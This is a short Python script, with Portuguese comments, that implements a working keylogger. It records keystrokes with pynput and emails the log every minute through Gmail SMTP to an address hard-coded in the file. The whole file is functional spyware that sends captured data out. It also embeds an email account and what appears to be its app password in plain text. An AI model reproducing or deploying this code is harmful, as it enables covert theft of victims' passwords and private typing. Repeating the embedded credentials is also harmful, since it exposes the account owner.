from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os

log = ""

#CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "testesthiago02@gmail.com"
EMAIL_DESTINO = "testesthiago02@gmail.com"
SENHA = "vswfdxnfqjiraozy"  

def enviar_email():
    global log
    try:
        if log:

            msg = MIMEText(log)
            msg["Subject"] = "Dados capturados pelo keylogger"
            msg["From"] = EMAIL_ORIGEM
            msg["To"] = EMAIL_DESTINO

            with smtplib.SMTP("smtp.gmail.com", 587, timeout=20) as server:
                server.ehlo()
                server.starttls()
                server.ehlo()
                server.login(EMAIL_ORIGEM, SENHA)
                server.send_message(msg)

            log = ""
        else:
            print("Nenhum dado novo para enviar.")
    except Exception as e:
        print("Erro ao enviar email:", e)
    finally:
        timer = Timer(60, enviar_email)
        timer.daemon = True
        timer.start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[BACKSPACE]"
        else:
            pass # Ignorar outras teclas especiais

# Inicia o keylogger e o envio automático de e-mails
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()  